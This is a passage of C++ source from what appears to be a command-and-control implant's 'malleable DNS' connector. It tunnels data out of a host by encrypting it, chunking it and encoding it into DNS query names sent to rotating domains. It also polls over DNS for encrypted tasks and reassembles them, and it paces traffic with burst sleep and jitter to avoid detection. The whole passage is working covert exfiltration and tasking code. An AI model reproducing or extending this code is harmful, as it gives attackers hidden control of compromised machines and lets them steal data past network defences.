            maxChunk = kMaxSafeFrame - kHeaderSize;

        if (total > kMaxUploadSize)
            total = kMaxUploadSize;

        // Reset upload tracking state
        ResetUploadState();
        this->uploadStartTime = DnsNow(this->functions);

        ULONG seqForSend = ++this->seq;
        ULONG offset = 0;
        BOOL uploadComplete = FALSE;
        int maxUploadRetries = 5;

        while (!uploadComplete && maxUploadRetries > 0) {
            // Find next unconfirmed offset
            ULONG sendOffset = offset;
            while (sendOffset < total && IsOffsetConfirmed(sendOffset)) {
                sendOffset += maxChunk;
            }

            if (sendOffset >= total) {
                // All offsets confirmed
                uploadComplete = TRUE;
                break;
            }

            ULONG chunk = total - sendOffset;
            if (chunk > maxChunk)
                chunk = maxChunk;

            ULONG frameSize = kHeaderSize + chunk;
            BYTE* frame = (BYTE*)MemAllocLocal(frameSize);
            if (!frame)
                return;

            DNS_META_V1 meta;
            MetaV1Init(&meta);
            if (this->downAckOffset > 0) {
                meta.metaFlags |= 0x01;
                meta.downAckOffset = this->downAckOffset;
            }
            memcpy(frame, &meta, kMetaSize);
            WriteBE32(frame + kMetaSize, total);
            WriteBE32(frame + kMetaSize + 4, sendOffset);
            memcpy(frame + kHeaderSize, data + sendOffset, chunk);

            BYTE* encryptedFrame = NULL;
            ULONG encryptedFrameSize = 0;
            if (!EncryptSessionData(frame, frameSize, g_Agent->SessionKey, &encryptedFrame, &encryptedFrameSize)) {
                MemFreeLocal((LPVOID*)&frame, frameSize);
                return;
            }
            MemFreeLocal((LPVOID*)&frame, frameSize);

            memset(dataLabel, 0, sizeof(dataLabel));
            if (!DnsCodec::BuildDataLabels(encryptedFrame, encryptedFrameSize, this->labelSize, dataLabel, sizeof(dataLabel))) {
                MemFreeLocal((LPVOID*)&encryptedFrame, encryptedFrameSize);
                return;
            }
            MemFreeLocal((LPVOID*)&encryptedFrame, encryptedFrameSize);

            ULONG putWireSeq = BuildWireSeq(seqForSend, kDnsSignalBits);
            DnsCodec::BuildQName(this->sid, "cdn", putWireSeq, this->idx, dataLabel, this->CurrentDomain(), qname, sizeof(qname));

            BYTE tmp[512];
            ULONG tmpSize = 0;
            BOOL putOk = FALSE;
            for (int retry = 0; retry < 3 && !putOk; retry++) {
                if (retry > 0) {
                    DnsDelay(this->functions, 100 + (DnsNow(this->functions) % 50));
                }
                putOk = QueryWithRotation(qname, this->qtype, tmp, sizeof(tmp), &tmpSize);
            }

            if (!putOk) {
                this->lastQueryOk = FALSE;
                maxUploadRetries--;
                continue;
            }
            // Parse PUT ACK response
            ULONG nextExpected = 0;
            BOOL complete = FALSE;
            BOOL needsReset = FALSE;
            if (tmpSize >= 4 && ParsePutAckResponse(tmp, tmpSize, &nextExpected, &complete, &needsReset)) {
                if (needsReset) {
                    // Server requested upload reset - restart from beginning
                    ResetUploadState();
                    offset = 0;
                    maxUploadRetries--;
                    continue;
                }
                if (complete) {
                    uploadComplete = TRUE;
                    break;
                }
                // Mark current offset as confirmed
                MarkOffsetConfirmed(sendOffset);
                this->lastAckNextExpected = nextExpected;

                // Check if server expects a different offset (gap detected)
                if (nextExpected < sendOffset && !IsOffsetConfirmed(nextExpected))
                    // Server wants us to resend an earlier fragment
                    offset = nextExpected;
                else
                    offset = sendOffset + chunk;
            }
            else {
                // Failed to parse response, assume current offset is ok and continue
                MarkOffsetConfirmed(sendOffset);
                offset = sendOffset + chunk;
            }

            // Inter-fragment pacing
            if (this->profile.burst_enabled && this->profile.burst_sleep > 0) {
                // Burst ON: use burst_sleep (milliseconds)
                ULONG pacing = this->profile.burst_sleep;
                ULONG jitterPct = this->profile.burst_jitter;
                if (jitterPct > 0 && jitterPct <= 90) {
                    ULONG jitterRange = (pacing * jitterPct) / 100;
                    ULONG jitterDelta = DnsNow(this->functions) % (jitterRange + 1);
                    pacing = pacing - (jitterRange / 2) + jitterDelta;
                    if (pacing < 10) pacing = 10;
                }
                DnsDelay(this->functions, pacing);
            }
            else if (this->sleepDelaySeconds > 0) {
                // Burst OFF: use sleep_delay (seconds -> milliseconds)
                ULONG pacing = this->sleepDelaySeconds * 1000;
                DnsDelay(this->functions, pacing);
            }
        }

        if (uploadComplete || offset >= total) {
            this->lastUpTotal = total;
            this->lastQueryOk = TRUE;
            this->consecutiveFailures = 0;
        }
        else {
            this->lastQueryOk = FALSE;
            this->consecutiveFailures++;

            if (this->consecutiveFailures >= 5) {
                this->hasPendingTasks = FALSE;
            }
        }

        // Send ACK if needed
        if (this->downAckOffset > 0)
            SendAck();
        return;
    }

    // Send heartbeat if no pending download and no pending tasks
    // Also send heartbeat if connection was lost (consecutiveFailures > 0) to recover
    if (!this->forcePoll && !this->downBuf && (!this->hasPendingTasks || this->consecutiveFailures > 0)) {
        SendHeartbeat();
        // If heartbeat indicates pending tasks, continue to API request
        if (!this->hasPendingTasks)
            return;
    }

    if (this->forcePoll)
        this->forcePoll = FALSE;

    // Handle download (GET)
    ULONG reqOffset = this->downFilled;
    ULONG nonce = DnsNow(this->functions) ^ (this->seq << 16) ^ (reqOffset * 31337);

    BYTE reqData[kReqDataSize];
    BYTE* encryptedReq = NULL;
    ULONG encryptedReqSize = 0;
    WriteBE32(reqData, reqOffset);
    WriteBE32(reqData + 4, nonce);
    if (!EncryptSessionData(reqData, kReqDataSize, g_Agent->SessionKey, &encryptedReq, &encryptedReqSize))
        return;

    CHAR reqLabel[128];
    memset(reqLabel, 0, sizeof(reqLabel));
    DnsCodec::Base32Encode(encryptedReq, encryptedReqSize, reqLabel, sizeof(reqLabel));
    MemFreeLocal((LPVOID*)&encryptedReq, encryptedReqSize);

    ULONG logicalSeq = ++this->seq;
    ULONG getWireSeq = BuildWireSeq(logicalSeq, kDnsSignalBits);
    memset(qname, 0, sizeof(qname));
    DnsCodec::BuildQName(this->sid, "api", getWireSeq, this->idx, reqLabel, this->CurrentDomain(), qname, sizeof(qname));

    BYTE respBuf[1024];
    ULONG respSize = 0;
    if (QueryWithRotation(qname, this->qtype, respBuf, sizeof(respBuf), &respSize) && respSize > 0) {
        this->lastQueryOk = TRUE;
        this->consecutiveFailures = 0;

        // Check for "no data" response: "OK" or empty/small response
        if ((respSize == 2 && respBuf[0] == 'O' && respBuf[1] == 'K') ||
            (respSize <= 4)) {
            this->hasPendingTasks = FALSE;  // Reset flag when server says "no data"
            return;
        }

        BYTE binBuf[1024];
        int binLen = DnsCodec::Base64Decode((const CHAR*)respBuf, respSize, binBuf, sizeof(binBuf));
        if (binLen <= 0) {
            ResetDownload();
            return;
        }

        BYTE* plainChunk = NULL;
        ULONG plainChunkSize = 0;
        if (!DecryptSessionData(binBuf, (ULONG)binLen, g_Agent->SessionKey, &plainChunk, &plainChunkSize)) {
            ResetDownload();
            return;
        }
        if (plainChunkSize > sizeof(binBuf)) {
            MemFreeLocal((LPVOID*)&plainChunk, plainChunkSize);
            ResetDownload();
            return;
        }
        memcpy(binBuf, plainChunk, plainChunkSize);
        binLen = (int)plainChunkSize;
        MemFreeLocal((LPVOID*)&plainChunk, plainChunkSize);

        const ULONG headerSize = 8;
        if (binLen > (int)headerSize) {
            ULONG total = ReadBE32(binBuf);
            ULONG offset = ReadBE32(binBuf + 4);
            ULONG chunkLen = binLen - headerSize;

            if (total > kMaxDownloadSize) {
                ResetDownload();
                return;
            }

            if (total > 0 && total <= kMaxDownloadSize && offset < total) {
                // Extract task nonce from first chunk (if this is offset 0)
                ULONG chunkTaskNonce = 0;
                if (offset == 0 && chunkLen >= 9)
                    chunkTaskNonce = ReadLE32(binBuf + headerSize + 1);

                // Determine if this is a new task or continuation
                BOOL isNewTask = FALSE;
                BOOL isValidContinuation = FALSE;

                if (!this->downBuf || this->downTotal == 0) {
                    // No current download - this must be a new task
                    isNewTask = TRUE;
                }
                else if (this->downTotal != total) {
                    // Different total size - definitely a new task
                    isNewTask = TRUE;
                }
                else if (offset == 0 && chunkTaskNonce != 0) {
                    // Offset 0 chunk with nonce - check if it's a new task
                    if (chunkTaskNonce != this->downTaskNonce) {
                        // Different nonce - new task
                        isNewTask = TRUE;
                    }
                    else if (this->downFilled > 0) {
                        // Same nonce but we already have data - this is a retransmission
                        // Ignore if we've already acked this
                        if (this->downAckOffset > 0) {
                            return;
                        }
                    }
                }
                else {
                    // Continuation chunk - validate offset
                    isValidContinuation = TRUE;
                }

                // Handle offset mismatch for continuation chunks
                if (isValidContinuation && offset != reqOffset) {
                    // Server sent different offset than we requested
                    if (offset == 0 && chunkLen >= 9) {
                        // Server is starting a new task - extract and check nonce
                        ULONG newNonce = ReadLE32(binBuf + headerSize + 1);

                        if (newNonce != 0 && newNonce != this->downTaskNonce) {
                            // New task started - reset and accept
                            ResetDownload();
                            isNewTask = TRUE;
                            chunkTaskNonce = newNonce;
                        }
                        else {
                            // Same task but server is resending from start - something wrong
                            // Request the offset we actually need by returning
                            return;
                        }
                    }
                    else if (offset < reqOffset) {
                        // Server sent an earlier offset - data we already have, ignore
                        return;
                    }
                    else {
                        // Server sent a later offset - we're missing data, request resend
                        // by not processing this and waiting for correct offset
                        return;
                    }
                }

                // Initialize new download buffer if needed
                if (isNewTask) {
                    if (this->downBuf && this->downTotal)
                        MemFreeLocal((LPVOID*)&this->downBuf, this->downTotal);

                    this->downBuf = (BYTE*)MemAllocLocal(total);
                    if (!this->downBuf) {
                        this->downTotal = 0;
                        this->downFilled = 0;
                        return;
                    }
                    this->downTotal = total;
                    this->downFilled = 0;
                    this->downAckOffset = 0;
                    if (offset == 0 && chunkTaskNonce != 0)
                        this->downTaskNonce = chunkTaskNonce;

                    // For new task, we must start at offset 0
                    if (offset != 0)
                        return;
                }

                // Copy chunk data to buffer
                ULONG end = offset + chunkLen;
                if (end > total)
                    end = total;
                ULONG n = end - offset;
                memcpy(this->downBuf + offset, binBuf + headerSize, n);

                // Update progress
                if (offset + n > this->downFilled)
                    this->downFilled = offset + n;
                this->downAckOffset = this->downFilled;

                if (this->downFilled >= this->downTotal)
                    FinalizeDownload();
                return;
            }
        }

        if (binLen > (int)headerSize) {
            ResetDownload();
            return;
        }

        this->recvData = (BYTE*)MemAllocLocal(binLen);
        if (!this->recvData)
            return;
        memcpy(this->recvData, binBuf, binLen);
        this->recvSize = (int)binLen;
    }
    else {
        // GET request failed - increment failure counter
        this->lastQueryOk = FALSE;
        this->consecutiveFailures++;

        if (this->consecutiveFailures >= 5) {
            this->hasPendingTasks = FALSE;
            this->downAckOffset = 0;
        }
    }
}

BYTE* ConnectorOpenMalleableDNS::RecvData()
{
    return this->recvData;
}

int ConnectorOpenMalleableDNS::RecvSize()
{
    return this->recvSize;
}

void ConnectorOpenMalleableDNS::RecvClear()
{
    if (this->recvData) {
        MemFreeLocal((LPVOID*)&this->recvData, (ULONG)this->recvSize);
        this->recvData = NULL;
        this->recvSize = 0;
    }
}

BOOL ConnectorOpenMalleableDNS::HasPendingOutput()
{
    return (this->pendingUpload != NULL && this->pendingUploadSize > 0);
}

BOOL ConnectorOpenMalleableDNS::IsBusy() const
{
    return (this->downBuf != NULL) || this->hasPendingTasks || (this->pendingUpload != NULL && this->pendingUploadSize > 0);
}
